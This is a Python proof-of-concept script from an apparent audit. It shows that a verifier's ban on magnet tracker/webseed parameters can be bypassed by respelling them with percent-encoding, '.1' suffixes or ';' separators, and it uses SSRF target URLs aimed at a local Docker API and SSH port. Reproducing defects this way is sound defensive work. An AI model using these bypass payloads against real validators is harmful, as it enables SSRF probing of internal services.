#!/usr/bin/env python3
"""WIRE-04: magnet SSRF-parameter ban (`tr=`/`ws=`/`xs=`/`as=`/`x.pe=`) is bypassable on the wire.

SPEC-01 §7 Step 9b.2 / SPEC-03 §4 / registry/locator-schemes.json: `magnet:` locators forbid the
embedded tracker / web-seed / source / peer parameters "on wire (WIRE_STRING) to prevent SSRF
tracker/webseed probing".

`_validate_locator_uri_step9b` (tools/seallink_verifier.py:93-99) lower-cases the query, splits
on `&` only and tests the RAW parameter text with `str.startswith(("tr=","ws=","xs=","as=","x.pe="))`.
It never percent-decodes the parameter NAME, never strips the magnet `.N` index suffix and never
treats `;` as a separator, while the LocatorUri schema pattern allows `%`, `.` and `;`. So the very
same parameters are admitted when spelled:

  * `%74r=`     - RFC 3986 §6.2.2.2: percent-encoded unreserved octets are EQUIVALENT to the literal
                  ("%74" == "t"); every standard query parser decodes names (shown below with urllib).
  * `tr.1=`     - magnet numbered-parameter convention (`xt.1`, `tr.1`, ...): the index is ignored by
                  clients (the code itself knows the convention: it refuses `xt.1=` as "no xt").
  * `dn=x;tr=`  - `;` is the alternate application/x-www-form-urlencoded pair separator.

Run from the repo root:
    .temp/venv/bin/python audit-artifacts/spec3-auth/poc_wire_04_locator_magnet_param_filter_bypass.py
Exit status 0 iff the defect reproduces.
"""
import re
import sys
from pathlib import Path
from urllib.parse import parse_qsl

sys.dont_write_bytecode = True
ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

V = sv.Tier1Verifier()
H = "ab" * 32
XT = "magnet:?xt=urn:btmh:1220" + H
SSRF = "http://127.0.0.1:2375/v1.41/containers/json"
FORBIDDEN = {"tr", "ws", "xs", "as", "x.pe"}

CARD = {"contact": "x@example.org", "display": "X", "kind": "person", "name": "id/mallory", "network": "main",
        "relays": [], "replaces": 0, "role": "x", "seq": 1, "transports": [], "type": "seallink-card/1"}


def wire(url):
    obj = dict(CARD, avatar={"sha256": H, "mime": "image/png", "bytes": 1024, "locators": [url]})
    try:
        ok, res = V.verify_wire_bytes(sl.jcs_encode(obj))
    except Exception as exc:
        return f"EXCEPTION {type(exc).__name__}: {exc}"
    return "ADMIT" if ok else res


def effective_params(url):
    """What a magnet client sees: RFC 3986 percent-decoding of names (urllib), `&`/`;` separators,
    and the magnet `.N` index suffix stripped (xt.1 / tr.1 convention)."""
    query = url.split("?", 1)[1]
    names = set()
    for chunk in query.replace(";", "&").split("&"):
        for name, _val in parse_qsl(chunk, keep_blank_values=True):
            names.add(re.sub(r"\.[0-9]+$", "", name.lower()))
    return names


def main() -> int:
    r_pos = wire(XT)
    print(f"POSITIVE CONTROL  {XT[:40]}…                         -> {r_pos}")

    neg_ok = True
    for p in ("tr", "TR", "ws", "xs", "as", "x.pe"):
        url = f"{XT}&{p}={SSRF}"
        got = wire(url)
        neg_ok = neg_ok and got == "WIRE_STRING"
        print(f"NEGATIVE CONTROL  …&{p}={SSRF[:24]}…  -> {got} (want WIRE_STRING)")

    attacks = [
        ("percent-encoded name  %74r=", f"{XT}&%74r={SSRF}"),
        ("percent-encoded name  t%72=", f"{XT}&t%72={SSRF}"),
        ("percent-encoded name  %77s=", f"{XT}&%77s={SSRF}"),
        ("percent-encoded name  %78s=", f"{XT}&%78s={SSRF}"),
        ("percent-encoded name  x%2Epe=", f"{XT}&x%2Epe=127.0.0.1:22"),
        ("numbered parameter    tr.1=", f"{XT}&tr.1={SSRF}"),
        ("numbered parameter    ws.1=", f"{XT}&ws.1={SSRF}"),
        ("numbered parameter    x.pe.1=", f"{XT}&x.pe.1=127.0.0.1:22"),
        ("';' pair separator    dn=x;tr=", f"{XT}&dn=x;tr={SSRF}"),
    ]
    hits = 0
    print()
    for label, url in attacks:
        got = wire(url)
        eff = sorted(effective_params(url) & FORBIDDEN)
        ok = got == "ADMIT" and bool(eff)
        hits += ok
        print(f"[{'VULN' if ok else ' ok '}] {label:32} -> {got:11} client-effective forbidden params: {eff}   spec: WIRE_STRING")

    print()
    if r_pos != "ADMIT" or not neg_ok:
        print("RESULT: controls failed -> fixture problem, NOT a confirmed reproduction")
        return 2
    if hits == len(attacks):
        print("RESULT: VULNERABLE - forbidden magnet tracker/webseed/source/peer parameters are wire-valid when re-spelled")
        return 0
    print("RESULT: not reproduced")
    return 1


if __name__ == "__main__":
    sys.exit(main())
